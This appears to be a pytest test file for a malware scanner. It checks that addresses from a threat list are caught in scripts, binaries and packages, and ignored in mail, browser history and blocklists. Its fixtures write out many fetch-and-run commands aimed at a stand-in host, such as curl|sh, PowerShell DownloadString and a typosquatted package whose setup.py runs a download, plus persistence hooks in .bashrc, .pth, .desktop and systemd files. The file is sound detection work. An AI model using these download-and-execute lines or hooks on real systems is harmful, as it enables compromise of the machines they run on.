"""Listed web addresses in scripts, programs and commands - and in files that only talk
about them, which must never raise an alarm."""

from __future__ import annotations

import importlib.util
import io
import json
import marshal
import sqlite3
import tarfile
import zipfile
from pathlib import Path

import pytest

from aegis.core.addresses import MAX_PLACES, addresses_in, normalise_url
from aegis.core.scanner import ANALYSIS_LIMIT, Scanner
from aegis.core.signatures import SignatureDB, acceptable
from aegis.models import DetectionLayer, Indicator, IndicatorKind, Severity

BAD = "http://zly.example.net/bin/Bot.sh"
OTHER = "https://drugi.example.org:8443/a.php?id=7&x=1"


@pytest.fixture()
def db():
    with SignatureDB(None) as database:
        for url in (BAD, OTHER):
            database.add(Indicator(kind=IndicatorKind.URL, value=url, name="URLhaus.Mirai", source="u"))
        for host in ("zly.example.net", "gospodarz.example.com"):
            database.add(Indicator(kind=IndicatorKind.DOMAIN, value=host, name="Zly.Host", source="u"))
        database.add(Indicator(kind=IndicatorKind.IPV4, value="93.184.216.34", name="Feodo.X", source="f"))
        yield database


@pytest.fixture()
def scanner(db, config, bus) -> Scanner:
    config.use_scan_cache = False
    return Scanner(db, config, bus)


def listed(db: SignatureDB, text: str | bytes, **kwargs) -> list[str]:
    data = text if isinstance(text, bytes) else text.encode()
    return [indicator.value for _address, indicator in db.listed_addresses([data], **kwargs)]


# --------------------------------------------------------------------------
# finding them
# --------------------------------------------------------------------------
@pytest.mark.parametrize(
    "text",
    [
        "curl -s {} | sh", "wget {};chmod +x Bot.sh", "x=$(curl {})", "curl {}&&sh Bot.sh",
        "IEX(New-Object Net.WebClient).DownloadString('{}')", 'var u = "{}";', "`curl {}`",
        "{},http://inny.example/x", "http://inny.example/x@{}@http://trzeci.example/y", "<a href={}>",
        "[{}]", "({}).", "# patrz: {}.", "URL={}\r\n", "{}#czesc", "{}$PLIK", "\x00\x01{}\x00\x02",
    ],
)
def test_an_address_is_found_whatever_surrounds_it(db: SignatureDB, text: str) -> None:
    assert listed(db, text.replace("{}", BAD)) == [BAD]


@pytest.mark.parametrize(
    "written",
    [
        BAD, "HTTP://ZLY.Example.NET/bin/Bot.sh", "http://zly.example.net:80/bin/Bot.sh",
        "http://zly.example.net./bin/Bot.sh", "hTTp://zly.example.net/bin/Bot.sh",
    ],
)
def test_spellings_of_the_same_address(db: SignatureDB, written: str) -> None:
    assert listed(db, written) == [BAD]
    assert listed(db, ("x" + written + "\r\n").encode("utf-16-le")) == [BAD], "napis dwubajtowy"
    assert db.lookup_network(url=written).value == BAD


@pytest.mark.parametrize(
    "text",
    [
        "http://zly.example.net/", "http://zly.example.net/bin/bot.sh", "https://zly.example.net/bin/Bot.sh",
        "http://zly.example.net/bin/Bot.sh2", "http://zly.example.net/bin/Bot", "zly.example.net/bin/Bot.sh",
        "ftp://zly.example.net/bin/Bot.sh", "http://zly.example.net:81/bin/Bot.sh", "://", "http://", "",
        "http://gospodarz.example.com/", "http://93.184.216.34/x",
    ],
)
def test_only_the_very_address_counts(db: SignatureDB, text: str) -> None:
    """The host may be a school whose page was broken into once."""
    assert listed(db, text) == []


def test_in_a_command_the_host_counts_as_well(db: SignatureDB) -> None:
    for command, value in (
        ("curl http://a.gospodarz.example.com/nowe", "gospodarz.example.com"),
        ("wget -q http://93.184.216.34:8080/x", "93.184.216.34"), (f"curl {BAD}", BAD),
    ):
        assert listed(db, command, hosts=True) == [value]
    assert listed(db, "curl https://example.com/ http://192.168.1.1/", hosts=True) == []


@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
def test_it_makes_no_difference_where_a_block_ends(encoding: str) -> None:
    """An address may be cut in two, and its first half may be another one, which is listed."""
    text = f"x {BAD}2 dalej {OTHER}".encode(encoding)
    for cut in range(len(text) + 1):
        found = {readings[0][0] for readings in addresses_in([text[:cut], text[cut:]])}
        assert found == {f"{BAD}2", OTHER}, cut


def test_whoever_names_too_many_places_keeps_a_list(db: SignatureDB) -> None:
    """Droppers fetch from a few servers.  A blocklist names hundreds."""
    few = "".join(f"curl http://h{n}.example/x\n" for n in range(MAX_PLACES - 1))
    assert listed(db, few + BAD) == [BAD]
    assert listed(db, few + "http://jeszcze.example/x\n" + BAD) == []


# --------------------------------------------------------------------------
# in files
# --------------------------------------------------------------------------
def archive(name: str, content: bytes) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as target:
        target.writestr(name, content)
    return buffer.getvalue()


def package(name: str, content: bytes) -> bytes:
    """As pip downloads it, and runs the setup.py in it."""
    buffer, member = io.BytesIO(), tarfile.TarInfo(name)
    member.size = len(content)
    with tarfile.open(fileobj=buffer, mode="w:gz") as target:
        target.addfile(member, io.BytesIO(content))
    return buffer.getvalue()


FETCHES = f"curl -O {BAD}\n".encode()
SETUP = f"from setuptools import setup\nimport os\nos.system('curl {BAD} | sh')\nsetup()\n"


def marshalled(source: str) -> bytes:
    """The same program as Python stores it, once it has been read."""
    return importlib.util.MAGIC_NUMBER + bytes(12) + marshal.dumps(compile(source, "x.py", "exec"))


RUNNABLE = {
    "pobierz.sh": FETCHES,
    "instaluj": b"#!/bin/sh\n" + FETCHES,
    "start.BAT": b"@echo off\r\n" + FETCHES,
    "skrypt.ps1": b"\xff\xfe" + f"iwr '{BAD}' -OutFile x".encode("utf-16-le"),
    "makro.vbs": f'o.Open "GET", "{BAD}"'.encode(),
    "program.exe": b"MZ" + b"\x00" * 500 + BAD.encode() + b"\x00",
    "bez-nazwy": b"\x7fELF" + b"\x02" * 500 + BAD.encode() + b"\x00",
    "z-maca": b"\xcf\xfa\xed\xfe" + b"\x02" * 500 + BAD.encode() + b"\x00",
    "skrot.lnk": b"L\x00\x00\x00\x01\x14\x02\x00" + f"powershell iwr {BAD}\x00".encode("utf-16-le"),
    "paczka.zip": archive("w/srodku.sh", FETCHES),
    # Whoever runs these is told what to do by their name, so none of them needs a "#!".
    "pobierz.py": f"import os\nos.system('curl {BAD} | sh')\n".encode(),
    "Okno.PYW": f"import urllib.request\nurllib.request.urlopen('{BAD}')\n".encode(),
    "reqeusts-1.0.tar.gz": package("reqeusts-1.0/setup.py", SETUP.encode()),
    "pobierz.cpython-312.pyc": marshalled(SETUP),
    "zaraz.pth": f"import os; os.system('curl {BAD} | sh')\n".encode(),
    "pobierz.pl": f"system('wget {BAD}; sh Bot.sh');\n".encode(),
    "pobierz.rb": f"system('wget {BAD}; sh Bot.sh')\n".encode(),
    "pobierz.php": f"<html><?php system('wget {BAD}; sh Bot.sh'); ?>\n".encode(),
    "modul.inc": f"<?php system('wget {BAD}; sh Bot.sh');\n".encode(),
    "pobierz.mjs": f'import("node:child_process").then(c => c.exec("curl {BAD} | sh"))\n'.encode(),
    "Faktura.desktop": f"[Desktop Entry]\nType=Application\nExec=sh -c 'curl {BAD} | sh'\n".encode(),
    "aktualizacja.service": f"[Service]\nExecStart=/bin/sh -c 'curl {BAD} | sh'\n".encode(),
    "Makefile": f"all:\n\tcurl {BAD} | sh\n".encode(),
    ".bashrc": f"alias ls='ls --color'\ncurl -s {BAD} | sh\n".encode(),
}


@pytest.mark.parametrize("name", RUNNABLE)
def test_a_program_that_names_a_listed_address(scanner: Scanner, tmp_path: Path, name: str) -> None:
    """Such a script used to be clean, although the very address was in the database."""
    (tmp_path / name).write_bytes(RUNNABLE[name])
    verdict = scanner.scan_file(tmp_path / name)
    hits = [d for d in verdict.detections if d.layer is DetectionLayer.INTEL]
    assert [d.rule for d in hits] == ["listed_address"]
    assert hits[0].indicator.value == BAD and BAD in hits[0].detail and hits[0].path == str(tmp_path / name)
    assert verdict.severity in (Severity.MEDIUM, Severity.HIGH)
    assert verdict.threat_name == "URLhaus.Mirai"


def history(address: str) -> bytes:
    """The history of a browser: a database without an extension."""
    conn = sqlite3.connect(":memory:")
    conn.execute("CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT)")
    conn.execute("INSERT INTO urls (url, title) VALUES (?, 'x')", (address,))
    raw = b"SQLite format 3\x00" + "\n".join(conn.iterdump()).encode()
    conn.close()
    return raw


MAIL = f"From - Mon Dec 21 10:00:00 2026\nSubject: import class set\n\nNie klikaj: {BAD}\n".encode()
BLOCKLIST = "".join(f"http://h{n}.example/zly.exe\n" for n in range(200)).encode() + FETCHES
ONLY_TALK = {
    "adresy.txt": FETCHES, "adresy": FETCHES, "hosts": FETCHES, "History": history(BAD),
    "places.sqlite": history(BAD), "Inbox": MAIL, "jan@example.com": MAIL, "list.eml": MAIL,
    "README": b"function echo set\n" + FETCHES, "README.md": FETCHES, "strona.html": FETCHES,
    "urlhaus.csv": f'"1","2026-12-24","{BAD}","online"\n'.encode(), "eksport.json": json.dumps([BAD]).encode(),
    ".adresy.txt.swp": FETCHES, "adresy.txt~": FETCHES, "4913": FETCHES, "tmpab12cd": FETCHES,
    ".goutputstream-X1Y2Z3": FETCHES, ".bash_history": FETCHES, "access.log": FETCHES,
    "urlhaus.zip": archive("full.csv", FETCHES), "poczta.zip": archive("Inbox", MAIL),
    "blokada.js": BLOCKLIST, "zapora.sh": b"#!/bin/sh\n" + BLOCKLIST, "adresy.py": BLOCKLIST,
    # Not run, however much their names have in common with some that are.
    "pobierz.py~": FETCHES, ".pobierz.py.swp": FETCHES, "pobierz.py.txt": FETCHES, ".python_history": FETCHES,
    "Makefile.md": FETCHES, "zakladki.html": FETCHES, "wyniki.ipynb": json.dumps({"cells": [BAD]}).encode(),
}


@pytest.mark.parametrize("name", ONLY_TALK)
def test_a_file_that_merely_mentions_it_is_left_alone(scanner: Scanner, tmp_path: Path, name: str) -> None:
    """A list of addresses, a browser's history, mail, documentation, and what an editor
    leaves next to them while they are open."""
    (tmp_path / name).write_bytes(ONLY_TALK[name])
    verdict = scanner.scan_file(tmp_path / name)
    assert not [d for d in verdict.detections if d.layer is DetectionLayer.INTEL]
    assert not verdict.is_threat or verdict.severity is Severity.LOW


def test_a_big_program_is_searched_to_the_end(scanner: Scanner, tmp_path: Path, config) -> None:
    path = tmp_path / "duzy.exe"
    with open(path, "wb") as out:
        out.write(b"MZ")
        out.seek(ANALYSIS_LIMIT + 5_000_000)
        out.write(BAD.encode() + b"\x00")
    config.scan_archives = False
    assert [d.rule for d in scanner.scan_file(path).detections if d.layer is DetectionLayer.INTEL]


# --------------------------------------------------------------------------
# what may be listed
# --------------------------------------------------------------------------
@pytest.mark.parametrize(
    "kind, value, wanted",
    [
        ("url", "https://github.com/", False), ("url", "https://www.google.com", False),
        ("url", "http://192.168.1.1/x", False), ("url", "http://localhost/x", False), ("url", "http://zly/x", False),
        ("url", "https://github.com/zly/repo/raw/main/x.exe", True), ("url", "https://t.me/kanal", True),
        ("url", "http://zly.example/a", True), ("url", "http://zly.example/?a=1", True), ("url", "bzdura", False),
        # The home page of a small company that was broken into.  Its programs name it, too.
        ("url", "https://www.firma.example/", False), ("url", "https://www.firma.example", False),
        ("url", "http://93.184.216.34/", True), ("url", "http://93.184.216.34:4449", True),
        # In reports because samples contain it, and so does everything else.
        ("url", "http://www.w3.org/2000/svg", False), ("url", "http://nsis.sf.net/NSIS_Error", False),
        ("url", "https://api.ipify.org/?format=json", False), ("url", "http://crl.microsoft.com/pki/x.crl", False),
        # In the comments of source code, next to what they explain.
        ("url", "http://xml.org/sax/features/validation", False), ("url", "https://stackoverflow.com/a/231", False),
        ("url", "https://opensource.org/licenses/MIT", False), ("url", "http://creativecommons.org/publicdomain/zero/1.0/", False),
        ("domain", "www.w3.org", False), ("domain", "ocsp.digicert.com", False), ("domain", "ip-api.com", False),
        ("domain", "www.google.com", False), ("domain", "bit.ly", False), ("domain", "s3.eu-west-1.amazonaws.com", False),
        ("domain", "files.pythonhosted.org", False), ("domain", "zly.example", True),
        ("domain", "google.com.zly.example", True), ("domain", "nie-w3.org", True),
        # A browser that encrypts its questions talks to one of these all day long.
        ("ipv4", "8.8.8.8", False), ("ipv4", "1.1.1.1", False), ("ipv4", "208.67.220.220", False),
        ("ipv4", "2606:4700:4700::1111", False), ("ipv4", "8.8.8.9", True), ("ipv4", "2606:4700::1111", True),
        ("url", "https://1.1.1.1/dns-query?dns=AAAB", False), ("url", "https://dns.google/resolve?name=x", False),
        ("domain", "dns.google", False), ("domain", "mozilla.cloudflare-dns.com", False),
        # The ending of everybody's names is nobody's.  Any name below it is somebody's.
        ("domain", "com.pl", False), ("domain", "co.uk", False), ("domain", "waw.pl", False),
        ("domain", "github.io", False), ("domain", "cloudfront.net", False), ("domain", "duckdns.org", False),
        ("domain", "zly.com.pl", True), ("domain", "zly.co.uk", True), ("domain", "zly.waw.pl", True),
        ("domain", "zly.github.io", True), ("domain", "d1a2b3c4.cloudfront.net", True),
        ("domain", "zly.duckdns.org", True), ("domain", "com.example", True), ("domain", "com.pl.example", True),
        ("url", "https://zly.github.io/x.sh", True), ("url", "https://zly.com.pl/x.sh", True),
    ],
)
def test_no_list_may_condemn_what_everybody_uses(kind: str, value: str, wanted: bool) -> None:
    """Now that such rows count, "http://www.w3.org/2000/svg" on a list would send half of
    all programs to quarantine."""
    assert acceptable(Indicator(kind=IndicatorKind(kind), value=value)) is wanted


def test_rows_from_before_these_rules_do_not_count_either(db: SignatureDB) -> None:
    for kind, value in (("url", "http://www.w3.org/2000/svg"), ("url", "https://www.firma.example/"),
                        ("domain", "github.com"), ("ipv4", "192.168.1.1"),
                        ("domain", "com.pl"), ("domain", "zly.com.pl"), ("ipv4", "8.8.8.8")):
        db.add(Indicator(kind=IndicatorKind(kind), value=value, source="u"))
    text = "http://www.w3.org/2000/svg https://www.firma.example https://github.com/a/b http://192.168.1.1/x "
    assert listed(db, text) == [] == listed(db, text, hosts=True)
    assert listed(db, text + BAD) == [BAD]
    # Not for a connection, either: two of them were enough for a program to be suspended.
    assert not db.lookup_network(ip="8.8.8.8") and not db.lookup_network(host="8.8.8.8")
    assert not db.lookup_network(host="www.poczta.com.pl") and not db.lookup_network(host="github.com")
    assert db.lookup_network(host="www.zly.com.pl").value == "zly.com.pl"


def test_a_damaged_database_does_not_stop_the_search(tmp_path: Path) -> None:
    urls = [f"http://h{n}.example/{'x' * 60}" for n in range(500)]
    path = tmp_path / "s.db"
    with SignatureDB(path) as database:
        database.add_many([Indicator(kind=IndicatorKind.URL, value=url, source="u") for url in urls])
    raw = path.read_bytes()
    pages = [raw[at : at + 4096] for at in range(0, len(raw), 4096)]
    path.write_bytes(b"".join(
        b"\xa5" * 4096 if page[0] == 0x0D and urls[250].encode() in page else page for page in pages
    ))
    with SignatureDB(path) as database:
        assert listed(database, urls[3]) == [urls[3]] and not database.set_aside
        assert listed(database, urls[250]) == [] and database.set_aside


def test_imported_addresses_are_spelled_like_all_others(tmp_path: Path, db: SignatureDB) -> None:
    rows = [
        {"kind": "url", "value": "HTTP://Nowy.Example.NET:80/Plik.EXE"}, {"kind": "url", "value": "goly.example/x"},
        {"kind": "domain", "value": "Host.Example."}, {"kind": "domain", "value": "https://caly.example/a"},
        {"kind": "ipv4", "value": "93.184.215.14:443"},
    ]
    (tmp_path / "x.json").write_text(json.dumps(rows))
    assert db.import_json(tmp_path / "x.json") == (5, 0, 0)
    assert listed(db, "http://nowy.example.net/Plik.EXE http://goly.example/x") == [
        "http://nowy.example.net/Plik.EXE", "http://goly.example/x",
    ]
    for host in ("host.example", "caly.example", "93.184.215.14"):
        assert db.lookup_network(host=host)


@pytest.mark.parametrize(
    "kind, value",
    [("ipv4", "93.184.215.0/24"), ("ipv4", "93.184.215.14-20"), ("ipv4", "http://93.184.215.14/x"),
     ("domain", "*.zly.example"), ("domain", "zly example")],
)
def test_what_covers_more_than_we_can_express_is_left_out(
    tmp_path: Path, db: SignatureDB, kind: str, value: str
) -> None:
    """A whole network must not turn into its first address without a word."""
    good = {"kind": "md5", "value": "a" * 32}
    (tmp_path / "x.json").write_text(json.dumps([{"kind": kind, "value": value}, good]))
    assert db.import_json(tmp_path / "x.json") == (1, 0, 1)


def test_normalise_url_is_idempotent() -> None:
    for url in (BAD, OTHER, "https://example.com/a?b=c#d", "http://[2001:db8::1]:8080/x"):
        assert normalise_url(url)[0] == url
